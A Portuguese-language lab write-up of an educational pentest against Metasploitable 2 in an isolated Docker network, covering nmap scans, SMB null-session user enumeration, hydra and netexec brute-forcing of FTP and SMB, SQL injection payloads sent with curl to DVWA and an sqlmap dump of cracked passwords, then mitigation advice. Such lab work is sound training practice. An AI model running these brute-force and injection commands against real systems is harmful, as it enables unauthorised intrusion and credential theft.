# Experimento de Pentest — Laboratório Docker `lab-pentest`

Ambiente isolado com Metasploitable 2 (alvo), Metasploit Framework (atacante 1) e Kali Linux (atacante 2).

> Aviso: este experimento é executado apenas em rede isolada (`lab-pentest`) com alvo vulnerável intencional, para fins educacionais.

## 1. Estrutura de diretórios

```bash
mkdir -p ~/Nonono/CiberSeg-DIO/opencode/Captura ~/Nonono/CiberSeg-DIO/opencode/Logs
```

- `opencode/` — diretório principal do experimento
- `opencode/Captura/` — capturas (saídas de terminal) do experimento
- `opencode/Logs/` — logs gerados pelas ferramentas

## 2. Rede e imagens

A rede já existia:

```bash
docker network create lab-pentest        # executado previamente
docker network ls                        # confirma lab-pentest (driver bridge)
```

Imagens disponíveis no sistema:

```bash
docker pull tleemcjr/metasploitable2:latest
docker pull metasploitframework/metasploit-framework:latest
docker pull kalilinux/kali-rolling:latest
```

```bash
docker images --format '{{.Repository}}:{{.Tag}}\t{{.ID}}\t{{.Size}}'
# tleemcjr/metasploitable2:latest              db90cb788ea1  1.51GB
# metasploitframework/metasploit-framework...  ad43943f7057  2.41GB
# kalilinux/kali-rolling:latest                09dd1e30daa1  124MB
```

## 3. Criação dos containers

Containers antigos (parados) foram removidos para garantir estado limpo:

```bash
docker rm -f kali-lab Mspt Mstb2
```

Criação:

```bash
docker run -dit --name alvo --hostname alvo --network lab-pentest \
  tleemcjr/metasploitable2:latest

docker run -dit --name atacante1 --hostname atacante1 --network lab-pentest \
  metasploitframework/metasploit-framework:latest tail -f /dev/null

docker run -dit --name atacante2 --hostname atacante2 --network lab-pentest \
  kalilinux/kali-rolling:latest tail -f /dev/null
```

Verificação:

```bash
docker ps --format '{{.Names}}\t{{.Status}}\t{{.Networks}}'
# alvo       Up ...  lab-pentest
# atacante1  Up ...  lab-pentest
# atacante2  Up ...  lab-pentest
```

## 4. Instalação de ferramentas no Kali (atacante 2)

A imagem `kalilinux/kali-rolling` é apenas o sistema base. Os repositórios estão em
`/etc/apt/sources.list.d/kali.sources` (formato deb822).

```bash
docker exec atacante2 bash -c 'apt-get update -qq'
docker exec -e DEBIAN_FRONTEND=noninteractive atacante2 bash -c \
  'apt-get install -y -qq --no-install-recommends kali-tools-top10 ftp smbclient \
   enum4linux-ng telnet dnsutils iputils-ping netcat-openbsd curl wget tcpdump'
```

Metapacote escolhido: **`kali-tools-top10`** (nmap, hydra, sqlmap, metasploit-framework,
netexec, burpsuite, john, responder, aircrack-ng, wireshark). Foram acrescentados
`ftp`, `smbclient`, `enum4linux-ng` e utilitários de rede para validação dos acessos.

Validação:

```bash
docker exec atacante2 bash -c 'for t in nmap hydra sqlmap ftp smbclient enum4linux-ng netexec curl ping; do command -v $t; done'
```

## 5. Endereçamento IP

```bash
for c in alvo atacante1 atacante2; do
  echo -n "$c: "
  docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' "$c"
done
```

| Container   | Função                  | IP           |
|-------------|-------------------------|--------------|
| `alvo`      | Metasploitable 2        | 172.18.0.2   |
| `atacante1` | Metasploit Framework    | 172.18.0.3   |
| `atacante2` | Kali Linux              | 172.18.0.4   |

## 6. Teste de conectividade

Nos dois atacantes:

```bash
docker exec atacante2 sh -c 'ping -c 3 -W 2 alvo'
docker exec atacante1 sh -c 'ping -c 3 -W 2 alvo'
```

Resultado: 3 pacotes enviados, 3 recebidos, 0% de perda (RTT médio ~0,08 ms).
Log: `Logs/01_conectividade.txt`.

## 7. Descoberta de SO, portas (1-9000) e serviços

Atacante 1 (Metasploit) — nmap com raw sockets:

```bash
docker exec atacante1 nmap -O -sV -sS -p 1-9000 --open alvo
```

Atacante 2 (Kali) — o binário do nmap do pacote Debian possui *file capabilities*
`cap_net_raw` que o Docker não concede; foi criado um wrapper sem capabilities e a
varredura usou `-sT`:

```bash
docker exec atacante2 sh -c 'cp /usr/lib/nmap/nmap /usr/local/bin/nmap.bin && \
  printf "#!/bin/sh\nexec /usr/local/bin/nmap.bin \"\$@\"\n" > /usr/local/bin/nmap && \
  chmod +x /usr/local/bin/nmap'
docker exec atacante2 nmap -sT -sV -p 1-9000 --open alvo
```

Portas abertas encontradas (mesmo resultado nos dois atacantes):

| Porta | Serviço     | Versão / banner                          |
|-------|-------------|------------------------------------------|
| 25    | smtp        | Postfix smtpd                            |
| 80    | http        | Apache httpd 2.2.8 (Ubuntu) DAV/2        |
| 139   | netbios-ssn | Samba smbd 3.x (WORKGROUP)               |
| 445   | netbios-ssn | Samba smbd 3.x (WORKGROUP)               |
| 2121  | ftp         | ProFTPD 1.3.1 (Debian)                   |
| 3306  | mysql       | MySQL 5.0.51a-3ubuntu5                   |
| 3632  | distccd     | distccd v1 (GNU 4.2.4 Ubuntu)            |
| 5432  | postgresql  | PostgreSQL 8.3.0 - 8.3.7                 |

Sistema operacional: o nmap reportou `OS: Unix`, host `metasploitable.localdomain`,
sem correspondência exata de fingerprint. O banner do Samba (`3.0.20-Debian`) e do
Apache (`2.2.8 Ubuntu`) confirma **Metasploitable 2 / Ubuntu 8.04**. O módulo
`auxiliary/scanner/smb/smb_version` (atacante 1) também reportou `Host is running Unix`,
SMBv1 e sem exigência de assinatura.

Logs: `Logs/02_nmap_portas_servicos_atacante2.txt`,
`Logs/03_nmap_SO_portas_servicos_atacante1.txt`, `Logs/09_smb_version_atacante1.txt`.

## 8. Enumeração de usuários

Atacante 2 (Kali), sessão nula SMB:

```bash
docker exec atacante2 enum4linux-ng -U alvo
docker exec atacante2 smbclient -L //alvo -N
```

Foram enumerados **35 usuários**, incluindo `root`, `msfadmin`, `user`, `service`,
`postgres`, `mysql`, `www-data`, `ftp`, `tomcat55`, `distccd`, `proftpd` etc.
A sessão anônima é aceita (`Server allows authentication via username '' and password ''`).
Logs: `Logs/04_enum_usuarios_smb_atacante2.txt`, `Logs/05_compartilhamentos_smb_atacante2.txt`.

Atacante 1 (Metasploit):

```bash
msfconsole -q -r /tmp/enum3.rc   # auxiliary/scanner/smb/smb_enumusers
msfconsole -q -r /tmp/enum2.rc   # auxiliary/scanner/smb/smb_lookupsid
```

Os módulos do Metasploit falharam com `STATUS_OBJECT_NAME_NOT_FOUND` contra o Samba
3.0.20 (inclusive forçando `SMB::ProtocolVersion 1`); o `smb_version` funcionou e
confirmou o SO. Logs: `Logs/06` a `Logs/09`.

## 9. Wordlists

Criadas nos dois atacantes (em `/root`) e copiadas para `Logs/`:

```bash
echo -e "god\ndeus\nuser\nmsfadmin\nadmin\nadministrator\nroot" > usuarios.txt
echo -e "123456\n1234567\n12345678\ngod\ndeus\npassword\nsenha\nqwerty\nmsfadmin" > senhas.txt
```

> Observação: os comandos devem ser executados com `bash`; com `sh` (dash), o `-e` e o
> `\n` ficam literais. As wordlists foram recriadas corrigidamente após detectar isso.

## 10. Exploração do FTP (porta 2121)

Serviços listados no item 7. Força bruta:

```bash
docker exec atacante2 hydra -L /root/usuarios.txt -P /root/senhas.txt \
  -s 2121 -t 4 -I alvo ftp
```

Resultado: **`login: msfadmin   password: msfadmin`** (1 senha válida).
Log: `Logs/10_ftp_hydra_atacante2.txt`.

Validação do acesso:

```bash
docker exec -i atacante2 ftp -inv alvo 2121 <<'EOF'
user msfadmin msfadmin
pwd
ls
quit
EOF
```

`230 User msfadmin logged in`; diretório remoto `/home/msfadmin`, com o diretório
`vulnerable`. Log: `Logs/11_ftp_acesso_validado_atacante2.txt`.

## 11. Exploração do SMB (porta 445)

Atacante 2:

```bash
docker exec atacante2 hydra -L /root/usuarios.txt -P /root/senhas.txt -t 1 -I alvo smb
docker exec atacante2 netexec smb alvo -u /root/usuarios.txt -p /root/senhas.txt --shares
```

O hydra não encontrou credenciais contra o Samba antigo; o **netexec** encontrou
**`ALVO\msfadmin:msfadmin`** e enumerou os shares `print$`, `tmp` (leitura/escrita),
`opt`, `IPC$`, `ADMIN$` e `msfadmin` (home, leitura/escrita).
Logs: `Logs/12_smb_hydra_atacante2.txt`, `Logs/13_smb_netexec_atacante2.txt`.

Atacante 1 (Metasploit):

```bash
msfconsole -q -r /tmp/smblog.rc   # auxiliary/scanner/smb/smb_login
```

Resultado: `[+] 172.18.0.2:445 - Success: '.\msfadmin:msfadmin'`.
Log: `Logs/14_smb_login_msf_atacante1.txt`.

Validação:

```bash
docker exec atacante2 smbclient -L //alvo -U msfadmin%msfadmin
docker exec atacante2 smbclient '//alvo/msfadmin' -U msfadmin%msfadmin -c 'pwd; ls'
docker exec atacante2 smbclient '//alvo/tmp' -U msfadmin%msfadmin -c 'pwd; ls'
```

Acesso confirmado ao home de `msfadmin` e ao share `tmp` com permissão de escrita.
Log: `Logs/15_smb_acesso_validado_atacante2.txt`.

## 12. Exploração do formulário web (porta 80)

Páginas descobertas na raiz: `/dvwa/`, `/mutillidae/`, `/phpMyAdmin/`, `/twiki/`, `/dav/`.

`Mutillidae`: a injeção `' OR 1=1 -- ` no login é refletida na query
(`SELECT * FROM accounts WHERE username='' OR 1=1 -- ' AND password='...'`), confirmando
SQLi, mas o banco configurado no app (`metasploit`) não contém a tabela `accounts`
(ela está em `owasp10`), então o bypass de autenticação não concluiu.

`DVWA`: o login usa `mysql_real_escape_string`, então a exploração foi feita na página
vulnerável de SQL Injection, com `security=low`:

```bash
curl -s -c /tmp/dvwa.cookies -X POST "http://alvo/dvwa/login.php" \
  -d "username=admin&password=password&Login=Login"
curl -s -b /tmp/dvwa.cookies -c /tmp/dvwa.cookies -X POST \
  "http://alvo/dvwa/security.php" -d "security=low&seclev_submit=Submit"
curl -s -b /tmp/dvwa.cookies \
  "http://alvo/dvwa/vulnerabilities/sqli/?id=1%27%20OR%20%271%27%3D%271&Submit=Submit"
```

A última requisição retornou 5 registros (admin, Gordon Brown, Hack Me, Pablo Picasso,
Bob Smith), confirmando a injeção. Log: `Logs/16_web_dvwa_preparacao_sqli.txt`.

Extração com sqlmap:

```bash
CK=$(grep PHPSESSID /tmp/dvwa.cookies | cut -f7)
sqlmap -u "http://alvo/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="security=low; PHPSESSID=$CK" --batch --threads=2 \
  --output-dir=/root/sqlmap-out -D dvwa -T users --dump
```

Tabela `dvwa.users` (5 entradas) extraída, com hashes quebrados pelo próprio sqlmap:

| usuário  | senha    |
|----------|----------|
| admin    | password |
| gordonb  | abc123   |
| 1337     | charley  |
| pablo    | letmein  |
| smithy   | password |

Log: `Logs/17_sqlmap_dvwa_dump_users.txt`.

Validação do acesso web com credencial obtida via SQLi:

```bash
curl -s -c /tmp/dvwa-valida.cookies -X POST "http://alvo/dvwa/login.php" \
  -d "username=gordonb&password=abc123&Login=Login"
curl -s -b /tmp/dvwa-valida.cookies "http://alvo/dvwa/index.php"
```

Resposta: `Location: index.php` e `logged in as 'gordonb'`.
Log: `Logs/18_web_acesso_validado_atacante2.txt`.

## 13. Resumo dos acessos obtidos

| Serviço | Credencial / método                  | Validação |
|---------|--------------------------------------|-----------|
| FTP     | `msfadmin:msfadmin` (hydra)          | `230 User msfadmin logged in`, `ls` em `/home/msfadmin` |
| SMB     | `msfadmin:msfadmin` (netexec/msf)    | `smbclient` nos shares `msfadmin` e `tmp` |
| Web     | SQLi + dump `dvwa.users` (sqlmap)    | login DVWA como `gordonb` com senha extraída (`abc123`) |

## 14. Sugestões de mitigação

- **FTP**: desativar ProFTPD e usar SFTP/SSH; proibir login anônimo; forçar senhas fortes e MFA; restringir por firewall.
- **SMB**: desabilitar SMBv1, exigir assinatura SMB, bloquear sessões nulas, remover compartilhamentos desnecessários e aplicar permissão mínima; senhas fortes.
- **Web (SQLi)**: usar *prepared statements* / ORM, validar entrada, princípio do menor privilégio no usuário do banco, WAF e revisão de código. DVWA/Mutillidae devem existir somente em laboratório isolado.
- **Geral**: desligar serviços não usados (distcc, PostgreSQL/MySQL expostos, SMTP), manter sistema atualizado, segmentar a rede e monitorar logs.

## 15. Arquivos gerados

```
opencode/
├── procedimentos.md
├── Captura/            # capturas PNG das saídas de terminal
│   ├── conectividade.png
│   ├── nmap_atacante1.png
│   ├── enum_usuarios_smb.png
│   ├── ftp_hydra.png
│   ├── ftp_acesso_validado.png
│   ├── smb_netexec.png
│   ├── smb_acesso_validado.png
│   ├── web_sqli_confirmado.png
│   ├── sqlmap_dump_users.png
│   └── web_acesso_validado.png
└── Logs/               # logs brutos das ferramentas + wordlists
```
